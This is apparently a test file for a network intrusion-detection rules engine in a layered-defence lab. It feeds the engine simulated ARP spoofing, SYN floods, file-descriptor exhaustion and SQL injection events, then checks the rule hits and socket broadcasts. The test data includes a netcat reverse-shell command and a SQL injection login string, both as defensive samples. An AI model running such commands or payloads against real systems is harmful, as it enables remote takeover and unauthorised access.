import assert from 'node:assert/strict';
import { after, test } from 'node:test';
import { createServer } from 'node:http';
import { once } from 'node:events';
import { io as connect } from 'socket.io-client';
import { DetectionRulesEngine } from '../src/detection-rules';
import type { ThreeLayerDefenseState } from '@shared/schemas';

const ALL_OFF: ThreeLayerDefenseState = {
  l1_network: false,
  l2_os: false,
  l3_app: false,
  l3_subflags: { anti_sqli: false, rate_limit: false, input_sanitization: false },
  updated_at: new Date().toISOString(),
};

const ALL_ON: ThreeLayerDefenseState = {
  l1_network: true,
  l2_os: true,
  l3_app: true,
  l3_subflags: { anti_sqli: true, rate_limit: true, input_sanitization: true },
  updated_at: new Date().toISOString(),
};

test('F2-T1: DetectionRulesEngine evaluates L1 (ARP, SYN burst), L2 (SSH, FD, pstree), and L3 (F2-T3 L7 rules)', () => {
  const engine = new DetectionRulesEngine();
  assert.equal(engine.getRules().length, 11);

  // 1) Normal packet -> OBSERVED (Intercept/Log only, no rule hit)
  const normal = engine.ingestCapturedPacket(
    {
      protocol: 'HTTP',
      src_ip: '192.168.1.103',
      dst_ip: '192.168.1.101',
      dst_port: 18000,
      http_method: 'GET',
      http_path: '/api/products',
      length_bytes: 180,
    },
    ALL_OFF,
  );
  assert.equal(normal.packet.verdict, 'OBSERVED');
  assert.equal(normal.rule_hit, null);
  assert.ok(normal.packet.wireshark_filter?.includes('http.request'));

  // 2) ARP Spoofing Reply with L1 OFF -> FLAGGED + L1-ARP-001 hit
  const arpFlagged = engine.ingestCapturedPacket(
    {
      protocol: 'ARP',
      src_ip: '192.168.1.102',
      dst_ip: '192.168.1.101',
      arp_opcode: 'REPLY',
      src_mac: 'aa:bb:cc:dd:ee:ff',
      metadata: { spoofed: true },
    },
    ALL_OFF,
    { attacker: '192.168.1.102' },
  );
  assert.equal(arpFlagged.packet.verdict, 'FLAGGED');
  assert.equal(arpFlagged.rule_hit?.rule_id, 'L1-ARP-001');
  assert.equal(arpFlagged.rule_hit?.defense_layer, 'L1_NETWORK');
  assert.equal(arpFlagged.rule_hit?.osi_layer, 2);

  // 3) ARP Spoofing Reply with L1 ON -> DROPPED + L1-ARP-001 hit
  const arpDropped = engine.ingestCapturedPacket(
    {
      protocol: 'ARP',
      src_ip: '192.168.1.102',
      dst_ip: '192.168.1.101',
      arp_opcode: 'REPLY',
      src_mac: 'aa:bb:cc:dd:ee:ff',
      metadata: { spoofed: true },
    },
    ALL_ON,
    { attacker: '192.168.1.102' },
  );
  assert.equal(arpDropped.packet.verdict, 'DROPPED');
  assert.equal(arpDropped.packet.blocked_by_layer, 'L1_NETWORK');
  assert.equal(arpDropped.rule_hit?.rule_id, 'L1-ARP-001');
  assert.equal(arpDropped.rule_hit?.mitigation_applied, 'SHIELD_BLOCKED');

  // 4) Host Telemetry triggers L1-SYN-001, L2-FD-001, L2-PROC-001
  const hostHits = engine.evaluateHostTelemetry(
    {
      metrics: {
        tcp_syn_recv: 48,
        open_fds: 900,
        max_fds: 1024,
        suspicious_processes: ['/bin/sh -c', 'nc -e /bin/sh 192.168.1.102 4444'],
      },
      arp_table: [
        {
          ip: '192.168.1.101',
          mac: 'aa:bb:cc:dd:ee:ff',
          expected_mac: '11:22:33:44:55:66',
          iface: 'eth0',
          role: 'TARGET_SERVER',
          spoofed: true,
          updated_at: new Date().toISOString(),
        },
      ],
    },
    ALL_OFF,
    { target: '192.168.1.101', attacker: '192.168.1.102' },
  );
  const hostRuleIds = hostHits.map((h) => h.rule_id);
  assert.equal(hostRuleIds.includes('L1-SYN-001'), true);
  assert.equal(hostRuleIds.includes('L1-ARP-001'), true);
  assert.equal(hostRuleIds.includes('L2-FD-001'), true);
  assert.equal(hostRuleIds.includes('L2-PROC-001'), true);

  // 5) F2-T3 L7 Telemetry log with rule_id + rule_match -> L7-SQLI-001 hit
  const l7Res = engine.evaluateL7Telemetry(
    {
      timestamp: new Date().toISOString(),
      method: 'POST',
      endpoint: '/api/auth/login',
      status_code: 401,
      response_time: 8,
      client_ip: '192.168.1.102',
      payload_summary: { body_preview: { username: "admin' --" } },
      is_suspicious: true,
      attack_tag: 'SQL_INJECTION',
      defense_action: 'blocked',
      rule_id: 'L7-SQLI-001',
      rule_match: {
        rule_id: 'L7-SQLI-001',
        rule_name: 'SQL Injection Signature (Auth / Query)',
        layer: 'L7_APPLICATION',
        category: 'SQL_INJECTION',
        severity: 'CRITICAL',
        client_ip: '192.168.1.102',
        endpoint: '/api/auth/login',
        matched_patterns: ['sql_quote_comment'],
        offending_payload: "admin' --",
      },
    },
    ALL_ON,
    { target: '192.168.1.101', attacker: '192.168.1.102' },
  );
  assert.equal(l7Res.packet.verdict, 'DROPPED');
  assert.equal(l7Res.rule_hit?.rule_id, 'L7-SQLI-001');
  assert.equal(l7Res.rule_hit?.defense_layer, 'L3_APP');

  // 6) Toggle rule OFF suppresses subsequent hits
  const disabled = engine.updateRule('L1-ARP-001', { enabled: false });
  assert.equal(disabled?.enabled, false);
  const arpIgnored = engine.ingestCapturedPacket(
    {
      protocol: 'ARP',
      src_ip: '192.168.1.102',
      dst_ip: '192.168.1.101',
      arp_opcode: 'REPLY',
      src_mac: 'aa:bb:cc:dd:ee:ff',
      metadata: { spoofed: true },
    },
    ALL_OFF,
    { attacker: '192.168.1.102' },
  );
  assert.equal(arpIgnored.rule_hit, null);
  assert.equal(arpIgnored.packet.verdict, 'OBSERVED');
});

test('F2-T1: Hub /api/telemetry/packets and /api/rules endpoints broadcast Socket.IO events', { timeout: 15000 }, async () => {
  const mockTarget = createServer((req, res) => {
    res.setHeader('Content-Type', 'application/json');
    res.end(
      JSON.stringify({
        status: 'online',
        flags: { l3_master: false, anti_sqli: false, rate_limit: false, input_sanitization: false },
      }),
    );
  });
  mockTarget.listen(0, '127.0.0.1');
  await once(mockTarget, 'listening');
  const targetPort = (mockTarget.address() as { port: number }).port;

  process.env.PORT = '0';
  process.env.HOST = '127.0.0.1';
  process.env.LAN_CONFIG_PATH = 'none';
  process.env.TARGET_APP_URL = `http://127.0.0.1:${targetPort}`;

  const { server, io } = await import('../src/server');
  if (!server.listening) await once(server, 'listening');
  const base = `http://127.0.0.1:${(server.address() as { port: number }).port}`;
  const socket = connect(base, { transports: ['websocket'], autoConnect: false });

  after(async () => {
    socket.disconnect();
    await new Promise<void>((r) => io.close(() => r()));
    mockTarget.closeAllConnections();
    await new Promise<void>((r) => mockTarget.close(() => r()));
  });

  const initialP = once(socket, 'INITIAL_STATE');
  socket.connect();
  const [initialState] = await initialP;
  assert.ok(initialState.detection_snapshot);
  assert.equal(initialState.detection_snapshot.rules.length, 11);

  // Batch ingest packets via POST /api/telemetry/packets
  const pktEventP = once(socket, 'PACKET_CAPTURE_UPDATE');
  const hitEventP = once(socket, 'RULE_HIT_UPDATE');

  const postRes = await fetch(`${base}/api/telemetry/packets`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      packets: [
        {
          protocol: 'ARP',
          src_ip: '192.168.1.102',
          dst_ip: '192.168.1.101',
          arp_opcode: 'REPLY',
          src_mac: 'aa:bb:cc:dd:ee:ff',
          length_bytes: 42,
          capture_node: 'target-server',
          iface: 'eth0',
          metadata: { spoofed: true },
        },
      ],
    }),
  });
  assert.equal(postRes.status, 200);
  const postData = (await postRes.json()) as { ingested_count: number; rule_hits_count: number };
  assert.equal(postData.ingested_count, 1);
  assert.equal(postData.rule_hits_count, 1);

  const [pktPayload] = await pktEventP;
  const [hitPayload] = await hitEventP;
  assert.equal(pktPayload.packets[0].matched_rule_id, 'L1-ARP-001');
  assert.equal(hitPayload.hits[0].rule_id, 'L1-ARP-001');

  // Toggle a rule via PATCH /api/rules/L1-SSH-001
  const catEventP = once(socket, 'RULES_CATALOG_UPDATE');
  const patchRes = await fetch(`${base}/api/rules/L1-SSH-001`, {
    method: 'PATCH',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ enabled: false }),
  });
  assert.equal(patchRes.status, 200);
  const [catPayload] = await catEventP;
  assert.equal(
    catPayload.rules.find((r: { rule_id: string }) => r.rule_id === 'L1-SSH-001')?.enabled,
    false,
  );

  // Query GET /api/telemetry/packets & GET /api/rules/hits
  const pktsRes = await fetch(`${base}/api/telemetry/packets?protocol=ARP`);
  const pktsData = (await pktsRes.json()) as { count: number };
  assert.ok(pktsData.count >= 1);

  const hitsRes = await fetch(`${base}/api/rules/hits?layer=L1_NETWORK`);
  const hitsData = (await hitsRes.json()) as { count: number };
  assert.ok(hitsData.count >= 1);

  // Restore L1-SSH-001 enabled
  await fetch(`${base}/api/rules/L1-SSH-001`, {
    method: 'PATCH',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ enabled: true }),
  });
});
